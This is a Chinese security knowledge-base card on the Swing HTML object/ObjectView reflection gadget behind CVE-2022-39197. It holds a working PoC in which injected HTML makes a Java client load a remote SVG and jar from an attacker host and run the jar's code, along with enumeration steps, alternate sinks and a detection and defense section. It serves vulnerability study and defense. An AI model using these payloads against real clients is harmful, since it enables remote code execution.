---
id: web-java-component-swing-html-object-classid-objectview-gadget
title: Swing HTML object classid 的 ObjectView 反射原语：任意 Component 无参构造 + 单 String setter（JSVGCanvas.setURI 链）
type: scenario
domain: web
path: web/java/component
technique: swing-html-object-classid-objectview-gadget
aliases:
- Swing HTML object gadget
- ObjectView 反射实例化
- classid param 注入
- JLabel html object
- JSVGCanvas setURI
- Swing 富文本 setter 调用
- CVE-2022-39197 根原语
tags:
- java
- swing
- jlabel
- objectview
- html-injection
- batik
- jsvgcanvas
- gadget
- rce
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V801
  verified_at: '2026-11-15T05:05:13+08:00'
  notes: 已对照原文正文与全部57张图片核对：ObjectView.createComponent（ReflectUtil.checkPackageAccess→Class.forName+newInstance→instanceof Component→setParameters）、setter 反射调用、Component 子类 126→28 枚举、JSVGCanvas.setURI→DocumentJarClassLoader→MANIFEST Script-Handler、checkCompatibleScriptURL 同源校验、Rhino 边界均与截图一致；补充说明原文 Exp 未实现接口、靠构造器副作用+cast 失败；未执行 payload
---

## 一句话结论

Java Swing 组件在文本以 `<html>` 开头时会走 HTML 解析器，而该解析器支持 `<object classid="全限定类名"><param name="属性" value="值">`：ObjectView 会反射实例化任意 `Component` 子类（要求 public 无参构造），再用 Introspector 找到单 String 参数的 setter 并调用——这是一个通用的「无参构造 + 单字符串 setter」gadget；把 classid 指向 Batik `JSVGCanvas`、param 指向 `URI`，即可远程加载 SVG 与恶意 jar 执行代码（CVE-2022-39197 等客户端 XSS→RCE 的根原语）。

## 原理

- **Swing 的 HTML 渲染**：`JLabel`/`JButton`/表格与树渲染器等组件的文本若以 `<html>` 开头，会交给 Swing HTML 解析器（HTMLDocument/HTMLEditorKit）处理；`HTML.Tag.OBJECT` 对应的视图工厂返回 `ObjectView`。
- **ObjectView 的反射实例化**：`ObjectView.createComponent()` 读取 `classid` 属性值，`Class.forName(classname, true, Thread.currentThread().getContextClassLoader())` 后调用 `newInstance()`（即 public 无参构造），并要求实例 `instanceof Component`；随后调用 `setParameters(comp, attr)`。
- **setParameters 的 setter 调用**：`Introspector.getBeanInfo(comp.getClass())` 取全部 PropertyDescriptor；对 `<param>` 中的每个属性名，若该类有同名可写属性、且 write method 恰好接受 1 个 String 参数，就 `MethodUtil.invoke(writer, comp, value)` 反射调用 setter。因此满足以下四点即可调用任意 setter：类继承 `Component`、有 public 无参构造、存在可写属性、setter 只有一个 String 参数。
- **可用链枚举**：从 `rt.jar` 与目标程序自带 jar（如 cobaltstrike.jar）导出所有 `Component` 子类（内部类需用 `外部类$内部类` 形式 forName），过滤「无参构造 + 单 String setter」，再人工研判危险 setter。文章在 cobaltstrike 依赖中从 126 个候选去重到 28 个，最终选中 `org.apache.batik.swing.JSVGCanvas.setURI`。
- **JSVGCanvas.setURI 到 RCE**：`setURI(String)` 会加载并解析远程 SVG；SVG 里 `<script type="application/java-archive" xlink:href="http://attacker/exp.jar">` 会让 Batik 用 `DocumentJarClassLoader` 下载 jar，读取 `META-INF/MANIFEST.MF` 的 `Script-Handler`（或 `SVG-Handler-Class`），反射实例化并执行（`ScriptHandler.run` / `EventListenerInitializer`）。Batik 的 `checkCompatibleScriptURL` 会检查 script URL 与 SVG 文档 `docPURL` 是否同源，因此 SVG 与 jar 必须放在同一攻击者服务上（同协议/主机/端口）。
- **边界**：SVG 内直接写 `<script>alert(1)</script>` 需要 Rhino（否则报 `org.mozilla.javascript.WrapFactory` ClassNotFound）；走 `application/java-archive` 的 jar 路线不依赖 Rhino。类必须在目标 classpath 中且可被上下文类加载器加载，JDK 的 `ReflectUtil.checkPackageAccess` 也可能限制部分包。

## 触发条件

- 目标 Java 程序（含客户端）把不可信字符串交给 Swing 组件做 HTML 渲染，且字符串能以 `<html>` 开头（如 CS 客户端进程名/用户名、日志面板、任何 JLabel/JButton 文本）。
- 目标 classpath 存在可用的 Component 子类及其单 String setter（典型为 Batik `JSVGCanvas.setURI`；也可选其它有危险 setter 的组件）。
- 目标能访问攻击者托管的 SVG 与 jar（两者同源），或 classpath 中有其它可触发本地副作用的 setter。
- 客户端未对字段做 HTML 转义/白名单，Swing HTML 解析器版本支持 object/param 标签（JDK 8 等常见版本）。

## 利用步骤

1. 确认渲染点按 HTML 解析：输入 `<html><b>x</b>` 观察文本加粗即可判断。
2. 验证反射原语：`<html><object classid='javax.swing.JLabel'><param name='text' value='hello'>`，显示内容应变为 hello。
3. 枚举 classpath 里的 Component 子类与单 String setter，筛出危险 sink（如 `JSVGCanvas.setURI`、`XSLTProcessorApplet.setStyleURL` 等）。
4. 构造 payload：`<html><object classid='org.apache.batik.swing.JSVGCanvas'><param name='URI' value='http://attacker/test.svg'>`。
5. 托管 test.svg（含 `application/java-archive` script 指向同源 jar）与 exp.jar（MANIFEST 写 `Script-Handler: Exp`；Exp 可在构造器里执行命令——原文的 Exp 未实现 ScriptHandler，Batik 实例化后 cast 失败抛 ClassCastException，但构造器副作用已完成；正规做法是实现 `ScriptHandler`/`EventListenerInitializer` 接口）。
6. 在渲染点提交 payload；客户端请求 SVG/jar、加载并执行 jar 内类，完成 RCE。若注入点有长度限制，可换到更长字段或改写枚举结果（见关联的 CS 进程列表注入）。

## PoC

验证反射 setter 原语：

```html
<html><object classid='javax.swing.JLabel'><param name='text' value='小惜'>
```

Batik RCE 链：

```html
<html><object classid='org.apache.batik.swing.JSVGCanvas'><param name='URI' value='http://127.0.0.1:1234/test.svg'>
```

```xml
<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink">
  <script type="application/java-archive" xlink:href="http://127.0.0.1:1234/exp.jar"></script>
</svg>
```

```text
# exp.jar 的 META-INF/MANIFEST.MF
Manifest-Version: 1.0
Script-Handler: Exp
```

Exp 类的构造器或 `ScriptHandler.run` / `EventListenerInitializer.initializeEventListeners` 中执行命令（原文本地验证弹出计算器）。

## 变体与关联

- CVE-2022-39197（CS 客户端进程名/用户名渲染）见 `pentest-c2-cobaltstrike-cve-2022-39197-client-rce-counter`；本卡是其底层 Swing HTML gadget 原语。
- PgJDBC `socketFactory=javax.swing.JLabel` 把该原语接到 JDBC 入口见 `web-java-component-pgjdbc-socketfactory-jlabel-batik-jsvgcanvas-rce`。
- Batik JSVGCanvas + SVG script jar 的 JNDI 工厂版本见 `web-java-deserialization-jndi-batik-jsvgcanvas-beanfactory-svg-jar`（该卡未展开 Swing object 标签与同源校验）。
- 其它 sink：`org.apache.xalan.client.XSLTProcessorApplet.setStyleURL/setDocumentURL`、`org.apache.batik.apps.svgbrowser.StatusBar.setMessage`、图形库组件的文本/URL setter 等；判定标准仍是「Component + 无参构造 + 单 String setter」。
- 长度受限时可把 payload 放到更长的上报字段，或 hook 进程枚举 API 改写显示名（见 CS 39197 卡）。

## 检测与防御

- 对进入 Swing 文本组件的不可信字段做 HTML 转义或强制纯文本，禁止 `<html>` 前缀被解析；过滤 `<object>`/`<param>` 标签。
- 升级客户端（Cobalt Strike ≥4.7.1）；移除/升级 Batik，禁用 `application/java-archive` 脚本加载；对 Java 客户端限制出站访问，避免加载远程 jar。
- 检测：客户端访问外部 SVG/jar、`DocumentJarClassLoader`/`ScriptHandler`/`EventListenerInitializer` 相关类加载、含 `<object classid=`/`<param name=` 的进程名/用户名/日志字段；Java 客户端异常加载未知 jar。
- 代码审计：搜索所有把用户可控字符串传入 JLabel/JButton/渲染器的位置，确认是否有 HTML 转义；排查 classpath 中带危险单 String setter 的 Component 子类。
